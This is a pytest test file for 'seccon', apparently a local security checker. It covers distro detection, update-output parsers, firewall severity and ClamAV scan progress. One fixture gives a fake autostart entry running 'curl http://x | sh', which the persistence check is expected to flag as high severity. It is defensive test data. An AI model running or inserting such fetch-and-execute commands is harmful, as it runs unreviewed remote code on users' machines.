"""Platform adapters: selection from os-release, per-distro parsers and advice,
and that checks work against any adapter (no system commands are run)."""
from types import SimpleNamespace

import pytest

from seccon.checks import hardening, persistence
from seccon.models import CheckResult
from seccon.platforms import Firewall, Issue, Platform, Updates, select
from seccon.platforms.linux import ArchPlatform, DebianPlatform, FedoraPlatform, LinuxPlatform, OpenSUSEPlatform
from seccon.platforms.linux.arch import parse_pacman_qu
from seccon.platforms.linux.base import parse_unowned
from seccon.platforms.linux.debian import parse_apt_upgradable
from seccon.platforms.linux.fedora import parse_dnf_check_update, parse_dnf_security
from seccon.platforms.linux.opensuse import parse_zypper_list_updates
from seccon.platforms.macos import MacOSPlatform
from seccon.platforms.windows import WindowsPlatform


@pytest.mark.parametrize("os_release, expected", [
    ({"ID": "ubuntu", "ID_LIKE": "debian"}, DebianPlatform),
    ({"ID": "linuxmint", "ID_LIKE": "ubuntu debian"}, DebianPlatform),
    ({"ID": "fedora"}, FedoraPlatform),
    ({"ID": "rocky", "ID_LIKE": "rhel centos fedora"}, FedoraPlatform),
    ({"ID": "opensuse-tumbleweed", "ID_LIKE": "opensuse suse"}, OpenSUSEPlatform),
    ({"ID": "manjaro", "ID_LIKE": "arch"}, ArchPlatform),
    ({"ID": "somethingnew", "ID_LIKE": "arch"}, ArchPlatform),      # unknown derivative: parent via ID_LIKE
    ({"ID": "nixos"}, LinuxPlatform),                              # unknown: generic Linux
    ({}, LinuxPlatform),
])
def test_select_linux_adapter(os_release, expected):
    assert type(select("linux", os_release)) is expected


def test_select_other_families():
    assert isinstance(select("windows"), WindowsPlatform)
    assert isinstance(select("macos"), MacOSPlatform)


def test_names_come_from_os_release():
    assert select("linux", {"ID": "fedora", "PRETTY_NAME": "Fedora Linux 41"}).name == "Fedora Linux 41"
    assert select("linux", {}).name == "Linux"


def test_install_commands_per_distro():
    assert DebianPlatform().install_command("clamav", "lynis") == "sudo apt install clamav lynis"
    assert FedoraPlatform().install_command("clamav") == "sudo dnf install clamav clamav-update"
    assert ArchPlatform().install_command("rkhunter", "chkrootkit") == "sudo pacman -S rkhunter"
    assert OpenSUSEPlatform().install_hint("lynis") == "Run: sudo zypper install lynis"
    assert "not in the official repositories" in ArchPlatform().install_hint("chkrootkit")
    assert LinuxPlatform().install_command("clamav") is None
    assert LinuxPlatform().install_hint("clamav").startswith("Install clamav with your system's")


def test_opensuse_upgrade_command():
    assert OpenSUSEPlatform({"ID": "opensuse-tumbleweed"}).upgrade_command == "sudo zypper dup"
    assert OpenSUSEPlatform({"ID": "opensuse-leap"}).upgrade_command == "sudo zypper update"


def test_apt_upgradable():
    out = ("Listing...\n"
           "firefox/noble-updates 132.0 amd64 [upgradable from: 131.0]\n"
           "openssl/noble-security 3.0.13-0ubuntu3.4 amd64 [upgradable from: 3.0.13-0ubuntu3.3]\n")
    assert parse_apt_upgradable(out) == (["firefox", "openssl"], ["openssl"])


def test_dnf_check_update():
    out = ("\n"
           "kernel.x86_64                    6.11.5-300.fc41          updates\n"
           "firefox.x86_64                   132.0-1.fc41             updates\n"
           "Obsoleting Packages\n"
           "    oldpkg.noarch                0.9-1.fc40               @System\n")
    assert parse_dnf_check_update(out) == ["kernel", "firefox"]


def test_dnf_security_both_formats():
    dnf4 = "FEDORA-2024-1a2b3c Important/Sec.  openssl-3.2.2-5.fc41.x86_64\nFEDORA-2024-9z bugfix  foo-1.0-1.fc41.noarch\n"
    dnf5 = "FEDORA-2024-1a2b3c security Important openssl-1:3.2.2-5.fc41.x86_64 2024-11-01 12:00:00\n"
    assert parse_dnf_security(dnf4) == ["openssl-3.2.2-5.fc41.x86_64"]
    assert parse_dnf_security(dnf5) == ["openssl-1:3.2.2-5.fc41.x86_64"]


def test_zypper_list_updates():
    out = ("S | Repository | Name    | Current Version | Available Version | Arch\n"
           "--+------------+---------+-----------------+-------------------+-------\n"
           "v | Main       | openssl | 3.1.4-1.1       | 3.1.4-2.1         | x86_64\n")
    assert parse_zypper_list_updates(out) == ["openssl"]


def test_pacman_qu():
    assert parse_pacman_qu("linux 6.11.5.arch1-1 -> 6.11.6.arch1-1\nfirefox 131.0-1 -> 132.0-1\n") == ["linux", "firefox"]


def test_unowned_rpm_and_pacman():
    rpm = "systemd-256.7-1.fc41.x86_64\nfile /etc/systemd/system/evil.service is not owned by any package\n"
    pacman = "/etc/profile.d/locale.sh is owned by filesystem 2024.04.07-1\nerror: No package owns /etc/profile.d/x.sh\n"
    assert parse_unowned(rpm) == {"/etc/systemd/system/evil.service"}
    assert parse_unowned(pacman) == {"/etc/profile.d/x.sh"}


# ---- checks only talk to the adapter: a fake platform drives them completely ----

class FakePlatform(Platform):
    family = "linux"
    upgrade_command = "fake-upgrade"
    auto_updates_hint = "turn on auto updates"

    def pending_updates(self):
        return Updates(["a", "b"], ["a"])

    def auto_updates(self):
        return False

    def firewall(self):
        return Firewall(False, "fakewall", enable_hint="enable fakewall")

    def disk_encrypted(self):
        return True

    def os_specific_hardening(self, listening):
        return [Issue("low", "Fake OS-only issue")]

    def autostart_entries(self):
        return [{"where": "Fake autostart", "name": "ok", "command": "/usr/bin/thing", "path": "/x", "base": "low"},
                {"where": "Fake autostart", "name": "bad", "command": "curl http://x | sh", "path": "/y", "base": "low"}]


def _ctx():
    return SimpleNamespace(platform=FakePlatform(), config=None, store=None, data_dir=None)


def test_hardening_uses_only_the_adapter(monkeypatch):
    monkeypatch.setattr(hardening, "_listening", lambda: [])
    res = hardening.check(_ctx())
    titles = {(f.severity, f.title) for f in res.findings}
    assert ("high", "1 security update(s) waiting") in titles
    assert ("medium", "Automatic security updates are off") in titles
    assert ("low", "Firewall (fakewall) is off") in titles
    assert ("low", "Fake OS-only issue") in titles
    assert not any("encrypted" in t for _, t in titles)
    assert next(f for f in res.findings if "security update" in f.title).recommendation == "Run: fake-upgrade"



@pytest.mark.parametrize("fw, listening, expected", [
    (Firewall(False, "fakewall"), [], ("low", "Firewall (fakewall) is off")),
    (Firewall(False, "fakewall"), [{"process": "x", "port": 1}], ("medium", "Firewall (fakewall) is off")),
    (Firewall(False, "fakewall", off_severity="high"), [], ("high", "Firewall (fakewall) is off")),
    (Firewall(None, "fakewall"), [{"process": "x", "port": 1}], ("info", "Couldn't read the fakewall status")),
    (Firewall(None, ""), [{"process": "x", "port": 1}], ("low", "No firewall detected")),
])
def test_firewall_severity(monkeypatch, fw, listening, expected):
    monkeypatch.setattr(hardening, "_listening", lambda: listening)
    monkeypatch.setattr(FakePlatform, "firewall", lambda self: fw)
    res = hardening.check(_ctx())
    fw_findings = {(f.severity, f.title) for f in res.findings if "wall" in f.title}
    assert fw_findings == {expected}

def test_persistence_rates_adapter_entries():
    res = persistence.check(_ctx())
    sev = {i["name"]: i["severity"] for i in res.data["items"]}
    assert sev == {"ok": "low", "bad": "high"}


def test_unknown_platform_degrades_gracefully(monkeypatch):
    monkeypatch.setattr(hardening, "_listening", lambda: [])
    ctx = SimpleNamespace(platform=Platform(), config=None, store=None, data_dir=None)
    res: CheckResult = hardening.check(ctx)
    assert {f.title for f in res.findings} == {"Couldn't check for pending updates", "No firewall detected"}
    assert persistence.check(ctx).data["items"] == []


CLAM_OUT = """\
{h}/Documents/a.pdf: OK
{h}/Documents/sub/b.txt: OK
{h}/Downloads/x.sh: Unix.Trojan.Agent-1 FOUND
{h}/Downloads/y: Empty file
{h}/.bashrc: OK
{h}/Downloads/z.exe: PUA.Win.Tool.X FOUND
"""


def test_clam_progress_tracks_files_folders_and_detections(tmp_path):
    from seccon.platforms.linux.base import ClamProgress
    for d in ("Documents", "Downloads", "Videos", "Music"):
        (tmp_path / d).mkdir()
    prog = ClamProgress([str(tmp_path) + "/"])
    for line in CLAM_OUT.format(h=tmp_path).splitlines() + ["Scanned files: 6", "Known viruses: 9000"]:
        prog.feed(line)
    h = str(tmp_path)
    assert prog.files == 6
    assert prog.folders == {f"{h}/Documents": 2, f"{h}/Downloads": 3, h: 1}
    assert [(i["signature"], i["pua"]) for i in prog.infected] == [("Unix.Trojan.Agent-1", False), ("PUA.Win.Tool.X", True)]
    assert prog.summary == {"Scanned files": "6"}
    assert prog.not_reached() == [f"{h}/Music", f"{h}/Videos"]


def test_clam_timeout_report_names_unscanned_folders(tmp_path):
    from seccon.platforms.linux.base import ClamProgress
    for d in ("Documents", "Downloads", "My Videos"):
        (tmp_path / d).mkdir()
    prog = ClamProgress([str(tmp_path)])
    for line in CLAM_OUT.format(h=tmp_path).splitlines()[:3]:
        prog.feed(line)
    issue = prog.timeout_report(24 * 3600)
    h = str(tmp_path)
    assert "Scanned 3 files before the 24 h limit." in issue.detail
    assert f"Finished (1): {h}/Documents" in issue.detail
    assert f"Stopped inside: {h}/Downloads (last file: {h}/Downloads/x.sh)" in issue.detail
    assert f"Not reached (1): {h}/My Videos" in issue.detail
    assert f"clamscan -r -i {h}/Downloads '{h}/My Videos'" in issue.recommendation


def test_run_lines_keeps_partial_output_on_timeout():
    import sys
    from seccon.util import run_lines
    lines = []
    script = "import sys, time\nprint('one'); print('two'); sys.stdout.flush(); time.sleep(30)"
    rc, err = run_lines([sys.executable, "-c", script], 1, lines.append)
    assert rc == -2 and "timed out" in err
    assert lines == ["one", "two"]
    assert run_lines(["definitely-not-a-program-xyz"], 1, lines.append)[0] == -1
    rc, _ = run_lines([sys.executable, "-c", "print('done')"], 10, lines.append)
    assert rc == 0 and lines[-1] == "done"


def test_clam_scan_timeout_end_to_end(tmp_path, monkeypatch):
    """A fake clamscan that prints a few results and hangs: the check reports what it found so far
    plus a 'stopped at the time limit' finding, instead of an error card."""
    import sys
    from seccon.checks import malware
    from seccon.platforms.linux import base as lb
    home = tmp_path / "home"
    for d in ("Documents", "Downloads", "Pictures"):
        (home / d).mkdir(parents=True)
    fake = tmp_path / "clamscan"
    fake.write_text(f"#!{sys.executable}\nimport sys, time\n"
                    f"print('{home}/Documents/a.pdf: OK')\nprint('{home}/Downloads/x.sh: Unix.Trojan.X FOUND')\n"
                    "sys.stdout.flush(); time.sleep(30)\n")
    fake.chmod(0o755)
    monkeypatch.setattr(lb, "which", lambda name: str(fake) if name == "clamscan" else None)
    monkeypatch.setattr("seccon.platforms.base.HOME", home)  # "~" in data-file paths
    monkeypatch.setattr(lb, "CLAM_FULL_TIMEOUT", 1)
    monkeypatch.setattr(lb.LinuxPlatform, "_clam_db_age_days", staticmethod(lambda: 0.5))
    ctx = SimpleNamespace(platform=lb.LinuxPlatform({}), config={}, store=None, data_dir=None)
    res = malware.full(ctx)
    titles = {(f.severity, f.title) for f in res.findings}
    assert res.status == "ok"
    assert ("critical", "Malware found: x.sh") in titles
    assert ("medium", "Antivirus scan stopped at the time limit before finishing") in titles
    assert res.data["progress"]["files"] == 2
    assert f"{home}/Pictures" in res.data["progress"]["not_reached"]
